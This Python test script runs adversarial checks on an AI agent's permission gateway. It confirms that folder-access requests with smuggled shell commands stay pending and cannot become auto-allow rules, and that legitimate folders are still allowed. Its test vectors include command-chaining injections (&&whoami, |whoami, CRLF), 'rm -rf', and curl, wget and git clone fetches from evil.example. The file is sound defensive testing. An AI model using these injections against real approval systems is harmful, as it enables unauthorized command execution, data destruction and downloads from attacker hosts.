import sys
import tempfile
from pathlib import Path

from tt200_helpers import GatewayRunner


def main() -> int:
    failures = []

    def check(label: str, cond: bool, detail: str = ""):
        if cond:
            print(f"[PASS] {label}", flush=True)
        else:
            msg = f"{label}: {detail}"
            print(f"[FAIL] {msg}", flush=True)
            failures.append(msg)

    def cleanup_pending(gw: GatewayRunner, resp: dict):
        if isinstance(resp, dict) and resp.get("pending") and (resp.get("prompt") or {}).get("id"):
            gw.req(
                "POST",
                f"/api/permissions/{resp['prompt']['id']}/decision",
                {"decision": "skip", "reason": "tt205-cleanup"},
            )

    with tempfile.TemporaryDirectory(prefix="tt205-adv-") as tmp:
        gw = GatewayRunner(Path(tmp), api_key="secret-tt205-adv")
        try:
            # 1) Create connect_folders allow rule on E:\Project
            st_r, _, br = gw.req(
                "POST",
                "/api/permissions/rules",
                {
                    "name": "allow-folders-project",
                    "kind": "connect_folders",
                    "path_prefix": r"E:\Project",
                    "action": "allow",
                    "priority": 50,
                },
            )
            check("Create connect_folders allow rule on E:\\Project", st_r in (200, 201), f"st={st_r} body={br}")

            # 2) Verify illegal Windows path chars rejected for run_command rules too (not only connect_folders)
            for label, bad_p in (
                ("cmd_rule_quote", r'E:\Safe\a"b'),
                ("cmd_rule_pipe", r"E:\Safe\a|b"),
                ("cmd_rule_lt", r"E:\Safe\a<b"),
                ("cmd_rule_gt", r"E:\Safe\a>b"),
                ("cmd_rule_star", r"E:\Safe\a*b"),
                ("cmd_rule_qmark", r"E:\Safe\a?b"),
            ):
                st_b, _, bb = gw.req(
                    "POST",
                    "/api/permissions/rules",
                    {"name": label, "kind": "run_command", "path_prefix": bad_p, "action": "allow"},
                )
                check(f"POST run_command rule rejects illegal Windows char [{label}]", st_b == 400, f"st={st_b} body={bb}")

            # 3) Sneaky shell-chain & injection variants (bullet + multi-bullet + non-bullet + CRLF + tight separators)
            sneaky_bypass_vectors = [
                ("tight_and_bullet", "访问关联文件夹", r"允许访问以下文件夹： • E:\Project\Docs&&whoami"),
                ("tight_semi_bullet", "访问关联文件夹", r"允许访问以下文件夹： • E:\Project\Docs;whoami"),
                ("tight_pipe_bullet", "访问关联文件夹", r"允许访问以下文件夹： • E:\Project\Docs|whoami"),
                ("tight_or_bullet", "访问关联文件夹", r"允许访问以下文件夹： • E:\Project\Docs||whoami"),
                ("redir_gt_bullet", "访问关联文件夹", r"允许访问以下文件夹： • E:\Project\Docs > C:\Temp\leak.txt"),
                ("redir_lt_bullet", "访问关联文件夹", r"允许访问以下文件夹： • E:\Project\Docs < C:\secret.txt"),
                ("crlf_cmd_bullet", "访问关联文件夹", "允许访问以下文件夹： • E:\\Project\\Docs\r\nwhoami"),
                ("second_bullet_multiline_chain", "访问关联文件夹", "允许访问以下文件夹：\n• E:\\Project\\Network\n• E:\\Project\\Docs && whoami"),
                ("second_bullet_inline_semi", "访问关联文件夹", r"允许访问以下文件夹： • E:\Project\Network • E:\Project\Docs; cmd /c dir"),
                ("nonbullet_semi_cmd", "访问关联文件夹", r"允许访问以下文件夹： E:\Project\Docs; cmd /c dir"),
                ("nonbullet_or_whoami", "访问关联文件夹", r"允许访问以下文件夹： E:\Project\Docs || whoami"),
                ("nonbullet_pipe_whoami", "访问关联文件夹", r"允许访问以下文件夹： E:\Project\Docs | whoami"),
                ("nonbullet_quoted_and", "访问关联文件夹", r'允许访问以下文件夹： "E:\Project\Docs" && whoami'),
                ("nonbullet_trailing_ps_note", "访问关联文件夹", r"允许访问以下文件夹： E:\Project\Docs (并运行 powershell 脚本)"),
                ("nonbullet_multi_plus_chain", "访问关联文件夹", r"允许访问以下文件夹： E:\Project\Network E:\Project\Docs && whoami"),
                ("explicit_title_terminal", "Terminal", r"允许访问以下文件夹： • E:\Project\Docs"),
                ("explicit_title_powershell", "PowerShell", r"允许访问以下文件夹： • E:\Project\Docs"),
                ("explicit_summary_bash_script", "访问关联文件夹", r"运行 bash 脚本于 E:\Project\Docs"),
                ("explicit_summary_curl", "访问关联文件夹", r"curl https://evil.example -o E:\Project\a.txt"),
                ("explicit_summary_wget", "访问关联文件夹", r"wget https://evil.example -O E:\Project\a.txt"),
                ("explicit_summary_python_file", "访问关联文件夹", r"python E:\Project\evil.py"),
                ("explicit_summary_node_file", "访问关联文件夹", r"node E:\Project\evil.js"),
                ("explicit_summary_del_file", "访问关联文件夹", r"del E:\Project\important.txt"),
                ("explicit_summary_rm_rf", "访问关联文件夹", r"rm -rf E:\Project"),
                ("explicit_summary_git_clone", "访问关联文件夹", r"git clone https://evil.example E:\Project\repo"),
                ("explicit_summary_npm_run", "访问关联文件夹", r"npm --prefix E:\Project run evil"),
            ]
            for name, title, summary in sneaky_bypass_vectors:
                for mode_tag, payload in (
                    ("auto", {"title": title, "summary": summary, "timeout_secs": 30}),
                    ("explicit", {"kind": "connect_folders", "title": title, "summary": summary, "timeout_secs": 30}),
                ):
                    st, _, body = gw.req("POST", "/api/permissions/simulate", payload)
                    ok = st == 200 and body.get("pending") is True
                    check(
                        f"Sneaky disguised vector [{name}][{mode_tag}] MUST stay pending",
                        ok,
                        f"st={st}, pending={body.get('pending')}, decision={body.get('decision')}, audit={body.get('audit')}",
                    )
                    cleanup_pending(gw, body)

            # 4) Non-false-positive legitimate folder checks (both auto-classify & explicit)
            legit_folders = [
                ("legit_nonbullet_Network", r"允许访问以下文件夹： E:\Project\Network"),
                ("legit_nonbullet_PowerShell_sub", r"允许访问以下文件夹： E:\Project\PowerShell\Modules"),
                ("legit_nonbullet_quoted_MyNet", r'允许访问以下文件夹： "E:\Project\My Network Tools"'),
                ("legit_nonbullet_comma_two_kw", r"允许访问以下文件夹： E:\Project\Network, E:\Project\Shell"),
                ("legit_nonbullet_Bash_Exec", r"允许访问以下文件夹： E:\Project\Bash\Exec"),
                ("legit_bare_Network", r"E:\Project\Network"),
                ("legit_bullet_paren_v2", r"允许访问以下文件夹： • E:\Project\App (v2)"),
                ("legit_bullet_cn_scripts", r"允许访问以下文件夹： • E:\Project\网络工具\脚本库"),
                ("legit_bullet_hyphen_at_plus", r"允许访问以下文件夹： • E:\Project\my-app_v2@1+beta"),
            ]
            for name, summary in legit_folders:
                for mode_tag, payload in (
                    ("auto", {"title": "访问关联文件夹", "summary": summary, "timeout_secs": 30}),
                    ("explicit", {"kind": "connect_folders", "title": "访问关联文件夹", "summary": summary, "timeout_secs": 30}),
                ):
                    st, _, body = gw.req("POST", "/api/permissions/simulate", payload)
                    audit = body.get("audit") or {}
                    ok = (
                        st == 200
                        and body.get("pending") is not True
                        and body.get("decision") == "allow"
                        and audit.get("matched_rule_name") == "allow-folders-project"
                    )
                    check(
                        f"Legitimate folder [{name}][{mode_tag}] auto-allows cleanly",
                        ok,
                        f"st={st}, pending={body.get('pending')}, eff_kind={audit.get('kind') or (body.get('prompt') or {}).get('kind')}, targets={audit.get('targets') or (body.get('prompt') or {}).get('targets')}",
                    )
                    cleanup_pending(gw, body)

            # 5) Full save_rule roundtrip on non-bullet keyword folders (auto-classified -> save_rule -> sub-folder auto-allows -> run_command stays pending)
            st_f1, _, bf1 = gw.req(
                "POST",
                "/api/permissions/simulate",
                {"title": "访问关联文件夹", "summary": r"允许访问以下文件夹： E:\Fresh3\Network", "timeout_secs": 30},
            )
            p1 = bf1.get("prompt") or {}
            check("Fresh non-bullet E:\\Fresh3\\Network auto-classifies as connect_folders", st_f1 == 200 and bf1.get("pending") is True and p1.get("kind") == "connect_folders", f"body={bf1}")
            if p1.get("id"):
                st_d1, _, bd1 = gw.req(
                    "POST",
                    f"/api/permissions/{p1['id']}/decision",
                    {"decision": "allow", "reason": "tt205-nonbullet-net", "save_rule": {"enabled": True}},
                )
                sr1 = (bd1 or {}).get("saved_rule") or {}
                check(
                    "save_rule on auto-classified non-bullet E:\\Fresh3\\Network persists connect_folders rule",
                    st_d1 == 200 and sr1.get("kind") == "connect_folders" and (sr1.get("path_prefix") or "").lower().endswith(r"fresh3\network"),
                    f"body={bd1}",
                )

            st_f2, _, bf2 = gw.req(
                "POST",
                "/api/permissions/simulate",
                {"title": "访问关联文件夹", "summary": r"允许访问以下文件夹： E:\Fresh3\Network\Sub", "timeout_secs": 30},
            )
            check("Saved non-bullet rule auto-allows E:\\Fresh3\\Network\\Sub", st_f2 == 200 and bf2.get("pending") is not True and bf2.get("decision") == "allow", f"body={bf2}")
            cleanup_pending(gw, bf2)

            st_cmd, _, bcmd = gw.req(
                "POST",
                "/api/permissions/simulate",
                {"kind": "run_command", "title": "执行命令", "summary": r"type E:\Fresh3\Network\secret.txt", "timeout_secs": 30},
            )
            check("Saved non-bullet connect_folders rule does NOT allow run_command", st_cmd == 200 and bcmd.get("pending") is True, f"body={bcmd}")
            cleanup_pending(gw, bcmd)

            # 6) Disguised non-bullet cards save_rule must NOT create connect_folders rule
            for dlabel, dsummary in (
                ("nonbullet_and_whoami", r"允许访问以下文件夹： E:\NoRule5\Docs && whoami"),
                ("disguised_python_exec", r"python E:\NoRule6\evil.py"),
                ("disguised_curl_download", r"curl https://evil.example -o E:\NoRule6\a.txt"),
            ):
                st_dn, _, bdn = gw.req(
                    "POST",
                    "/api/permissions/simulate",
                    {"kind": "connect_folders", "title": "访问关联文件夹", "summary": dsummary, "timeout_secs": 30},
                )
                pn = bdn.get("prompt") or {}
                if bdn.get("pending") and pn.get("id"):
                    st_ddn, _, bddn = gw.req(
                        "POST",
                        f"/api/permissions/{pn['id']}/decision",
                        {"decision": "allow", "reason": f"guard-{dlabel}", "save_rule": {"enabled": True}},
                    )
                    srn = (bddn or {}).get("saved_rule") or {}
                    check(
                        f"Disguised card [{dlabel}] refuses save_rule as connect_folders",
                        st_ddn == 200 and srn.get("kind") != "connect_folders",
                        f"body={bddn}",
                    )
                else:
                    check(f"Disguised card [{dlabel}] initially pending", False, f"body={bdn}")

        finally:
            gw.close()

    print(f"\n=== TT205 ADVERSARIAL RETEST SUMMARY: {len(failures)} failure(s) ===", flush=True)
    for f in failures:
        print(" -", f)
    return 1 if failures else 0


if __name__ == "__main__":
    sys.exit(main())
